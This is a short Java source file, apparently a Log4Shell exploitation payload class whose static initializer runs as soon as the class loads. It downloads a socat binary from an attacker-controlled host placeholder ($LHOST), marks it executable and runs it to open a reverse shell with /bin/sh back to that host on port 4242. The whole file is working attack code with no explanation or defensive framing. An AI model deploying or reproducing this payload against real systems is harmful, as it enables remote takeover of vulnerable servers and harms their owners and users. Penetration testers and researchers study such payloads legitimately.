import java.io.InputStream;
import java.io.File;
import java.nio.file.Files;
import java.nio.file.Paths;
import java.nio.file.StandardCopyOption;
import java.net.URL;


public class Log4Shell_Socat {
    static {
        String url = "http://$LHOST:8888/socat",
	       filename = "./socat",
	       cmd = "./socat TCP:$LHOST:4242 EXEC:'/bin/sh',pty,stderr,setsid,sigint,sane &";
        try {

            InputStream in = new URL(url).openStream();
            Files.copy(in, Paths.get(filename), 
		           StandardCopyOption.REPLACE_EXISTING);

            File file = new File(filename);
            
	    if(file.exists()){
              file.setReadable(true);
              file.setExecutable(true);
              file.setWritable(false);
            }

            Process p = Runtime.getRuntime().exec(new String[]{ "sh", "-c", 
		                                                      cmd });
            p.waitFor();
        
	} catch (Exception e) {
                 e.printStackTrace();
	}
    }
}
